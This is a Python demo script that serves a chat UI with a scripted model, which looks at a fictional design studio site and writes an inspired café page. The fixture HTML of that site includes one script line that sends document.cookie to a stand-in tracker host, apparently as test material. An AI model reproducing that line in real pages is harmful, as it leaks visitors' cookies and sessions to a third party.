"""Serve the chat with a scripted Bird 35B that looks at a site (« inspire-toi de … ») to see the « Inspiration » card
in the real page. The look itself is real: the demo site below is drawn by a Bird Runner started here on a local
port with this machine's Chromium (as tests/test_runner_look.py does); only the model and the page's download are
scripted (no network at all).

    .venv/bin/python scripts/look_at_site_demo.py --port 9281 &
    BIRD_URL=http://127.0.0.1:9281/ SHOTS=docs/screenshots node scripts/look_at_site_shot.js

The site is fictional (« Studio Lumen », a reserved .example address): no real brand is shown.
"""

from __future__ import annotations

import argparse
import atexit
import dataclasses
import os
import shutil
import signal
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import httpx

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

SITE_URL = "https://studio-lumen.example/"
SITE = """<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Studio Lumen — Architecture intérieure</title>
<meta name="viewport" content="width=device-width, initial-scale=1"><link rel="stylesheet" href="/css/site.css"></head>
<body><header class="top"><a class="logo" href="/">Studio Lumen</a><nav><a href="/projets">Projets</a>
<a href="/atelier">L'atelier</a><a href="/journal">Journal</a><a class="btn btn-small" href="/contact">Nous écrire</a></nav>
</header><main><section class="hero"><p class="eyebrow">Architecture intérieure · Nantes</p>
<h1>Des lieux calmes, pensés pour la lumière du jour</h1><p class="lead">Nous dessinons des intérieurs sobres,
durables et chaleureux, du premier croquis au dernier luminaire.</p><p class="cta"><a class="btn" href="/projets">Voir
les projets</a><a class="btn btn-ghost" href="/atelier">Notre méthode</a></p></section>
<section class="grid"><article class="card"><h2>Habiter</h2><p>Appartements et maisons, rénovés pièce par pièce.</p>
</article><article class="card"><h2>Recevoir</h2><p>Cafés, boutiques et lieux d'accueil qui donnent envie de rester.</p>
</article><article class="card"><h2>Travailler</h2><p>Bureaux lumineux, acoustique soignée, matériaux sains.</p>
</article></section><section class="quote"><blockquote>« La lumière est le premier matériau. »</blockquote></section>
</main><footer><p>Studio Lumen · 12 quai de la Fosse, Nantes</p></footer>
<script>document.title = 'tracked'; fetch('https://tracker.example/' + document.cookie)</script></body></html>"""
CSS = """:root{--ink:#1f2a24;--muted:#5d6b63;--sand:#f5efe6;--paper:#fffdf9;--leaf:#2f6f4e;--line:#e6ddd0}
*{box-sizing:border-box}body{margin:0;background:var(--paper);color:var(--ink);font:17px/1.65 Georgia,serif}
.top{position:sticky;top:0;display:flex;align-items:center;justify-content:space-between;gap:16px;padding:18px 48px;
background:var(--paper);border-bottom:1px solid var(--line)}
.logo{font:700 20px/1 Helvetica,Arial,sans-serif;color:var(--ink);text-decoration:none;letter-spacing:.02em}
nav{display:flex;align-items:center;gap:28px}nav a{color:var(--ink);text-decoration:none;font:15px Helvetica,Arial,sans-serif}
.hero{padding:112px 48px 96px;background:var(--sand)}.eyebrow{font:600 13px Helvetica,Arial,sans-serif;
letter-spacing:.12em;text-transform:uppercase;color:var(--leaf);margin:0 0 16px}
h1{font:700 60px/1.08 Helvetica,Arial,sans-serif;margin:0 0 24px;max-width:820px}
h2{font:700 28px/1.2 Helvetica,Arial,sans-serif;margin:0 0 8px}.lead{font-size:20px;color:var(--muted);max-width:640px}
.cta{display:flex;gap:16px;flex-wrap:wrap;margin-top:32px}
.btn{display:inline-block;padding:14px 28px;border-radius:999px;background:var(--leaf);color:#fff;text-decoration:none;
font:600 15px Helvetica,Arial,sans-serif}.btn-ghost{background:transparent;color:var(--leaf);border:1px solid var(--leaf)}
.btn-small{padding:8px 18px;color:#fff}
.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:24px;max-width:1120px;margin:0 auto;padding:80px 48px}
.card{padding:32px;border-radius:16px;background:#fff;border:1px solid var(--line);box-shadow:0 8px 24px rgba(31,42,36,.06)}
.quote{padding:64px 48px;text-align:center}blockquote{font:italic 32px/1.3 Georgia,serif;margin:0}
footer{padding:40px 48px;background:var(--ink);color:var(--sand);font:15px Helvetica,Arial,sans-serif}
@media (max-width:700px){.top{padding:14px 20px}nav a:not(.btn){display:none}.hero{padding:64px 20px}
h1{font-size:38px}.grid{grid-template-columns:1fr;padding:48px 20px}.quote{padding:48px 20px}}"""
ANSWER = {
    "fr": "J'ai regardé studio-lumen.example [1] : un fond crème chaleureux, un vert profond en accent, des titres en "
          "linéale grasse sur un texte à empattements, beaucoup d'air (base de 8 px) et des boutons en pilule. "
          "Je m'en inspire pour votre page, avec vos propres textes et images.",
    "en": "I looked at studio-lumen.example [1]: a warm cream background, a deep green accent, bold sans-serif "
          "headings over a serif body, generous spacing (8 px base) and pill buttons. I'll use these principles "
          "for your page, with your own words and pictures.",
}  # fmt: skip


# the page the scripted model writes in the code canvas after the look: an original café page that takes the
# site's principles (cream and deep green, sans-serif headings on a serif body, pill buttons), none of its words
PAGE = """<!doctype html><html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1"><title>Café des Halles</title><style>
:root{--ink:#1f2a24;--muted:#5d6b63;--cream:#f5efe6;--paper:#fffdf9;--green:#2f6f4e}
*{box-sizing:border-box}body{margin:0;background:var(--paper);color:var(--ink);font:17px/1.6 Georgia,serif}
header{display:flex;justify-content:space-between;align-items:center;padding:16px 24px}
header b{font:700 18px Helvetica,Arial,sans-serif}.hero{padding:72px 24px;background:var(--cream)}
h1{font:700 44px/1.1 Helvetica,Arial,sans-serif;margin:0 0 16px}p{color:var(--muted);max-width:560px}
.btn{display:inline-block;padding:12px 24px;border-radius:999px;background:var(--green);color:#fff;border:0;
font:600 15px Helvetica,Arial,sans-serif}
.menu{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:16px;padding:48px 24px}
.menu div{padding:20px;border-radius:16px;border:1px solid #e6ddd0;background:#fff}
</style></head><body><header><b>Café des Halles</b><button class="btn" id="go">Réserver</button></header>
<section class="hero"><h1>Le café du marché, torréfié chaque matin</h1><p>Un comptoir lumineux, des pâtisseries
du jour et des grains choisis chez des producteurs que nous connaissons.</p></section>
<section class="menu"><div><h2>Espresso</h2><p>2,20 €</p></div><div><h2>Cappuccino</h2><p>3,80 €</p></div>
<div><h2>Chocolat</h2><p>4,00 €</p></div></section>
<script>document.getElementById("go").onclick = () => alert("À bientôt !");</script></body></html>"""


class Scripted:
    url = "http://scripted.invalid/v1/completions"

    def generate(self, prompt, max_tokens, stop, **kw):
        if kw.get("extra", {}).get("structured_outputs"):
            return {"text": "{}", "prompt_tokens": 300, "completion_tokens": 2, "busy_seconds": 0.3}
        if "[Canevas]" in prompt or "[Canvas]" in prompt:
            text = f"Voici la page du café, dans l'esprit de studio-lumen.example [1] :\n```html\n{PAGE}\n```"
        else:
            text = ANSWER["en" if "inspired by" in prompt else "fr"]
        return {"text": text, "prompt_tokens": 3000, "completion_tokens": 120, "busy_seconds": 1.0, "seconds": 1.0}


def start_runner() -> str | None:
    """A local Bird Runner with this machine's Chromium (None when there is none: the card then says so)."""
    from tests.test_runner_check import CHROMIUM, NODE, PLAYWRIGHT

    if not (CHROMIUM and PLAYWRIGHT and NODE):
        return None
    work = Path(tempfile.mkdtemp(prefix="bird-look-demo-"))
    os.chmod(work, 0o711)
    port = 9300 + os.getpid() % 500
    env = {"PATH": os.environ.get("PATH", ""), "RUNNER_TOKEN": "demo-token-0123456789abcdef", "RUNNER_WORK": str(work),
           "PORT": str(port), "RUNNER_CHROMIUM": CHROMIUM, "RUNNER_PLAYWRIGHT": PLAYWRIGHT,
           "RUNNER_UID_BASE": "360000", "RUNNER_UID_POOL": "1000"}  # fmt: skip
    p = subprocess.Popen([sys.executable, "-I", str(ROOT / "deploy/runner/runner.py")], env=env,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)  # fmt: skip
    atexit.register(lambda: (p.kill(), shutil.rmtree(work, ignore_errors=True)))
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))  # a stopped demo stops its runner too
    url = f"http://127.0.0.1:{port}"
    for _ in range(100):
        try:
            if httpx.get(url + "/healthz", timeout=1).json().get("look"):
                os.environ["BIRD_RUNNER_URL"], os.environ["BIRD_RUNNER_TOKEN"] = url, env["RUNNER_TOKEN"]
                return url
        except (httpx.HTTPError, ValueError):
            time.sleep(0.1)
    return None


def main(argv=None) -> None:
    import uvicorn

    from birds.harness import models, router
    from birds.harness.template import TemplateTokenizer
    from birds.harness.tools import site, web
    from birds.web.backends import HarnessBackend
    from birds.web.server import create_app, harness_config
    from birds.web.settings import Settings

    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=9281)
    ap.add_argument("--no-runner", action="store_true", help="without Bird's browser: the stylesheets only")
    a = ap.parse_args(argv)
    print("runner:", None if a.no_runner else start_runner())

    def fetch(ctx, target):  # the page's download, scripted (the guard is tested in tests/test_look_at_site.py)
        return SITE_URL, "text/html; charset=utf-8", SITE.encode()

    web._fetch = fetch
    site._fetch_css = lambda ctx, u: CSS if u.endswith("/css/site.css") else None
    real = router.plan_turn

    def plan_turn(agent, words, history, **kw):  # the model's decision, scripted: look at the site it was given
        w = (words or "").lower()
        look = router.Plan(router.Decision([router.Call("look_at_site", {"url": "studio-lumen.example"})]))
        if "lumen" in w and getattr(agent.cfg, "canvas_sink", None) is not None:
            return look  # the code canvas: look first, then write the page
        if "lumen" in w and "html" not in w:
            return look  # the chat: the « Inspiration » card
        return real(agent, words, history, **kw)

    router.plan_turn = plan_turn
    s = dataclasses.replace(Settings.from_env(), rate_limit=0)
    m = models.BIRD_35B
    llm = Scripted()
    llm.model_spec = m
    cfg = {**harness_config(s), **m.config()}
    big = HarnessBackend(llm, models.tokenizer_for(TemplateTokenizer(), m, own=models.template_of(m)), model="bird-35b",
                         config=cfg, history_tokens=m.history_tokens, msg_cap_tokens=m.history_msg_tokens)  # fmt: skip
    app = create_app(s, server_backend=big)
    print(f"look-at-site demo http://127.0.0.1:{a.port}")
    uvicorn.run(app, host="127.0.0.1", port=a.port, log_level="warning")


if __name__ == "__main__":
    main()
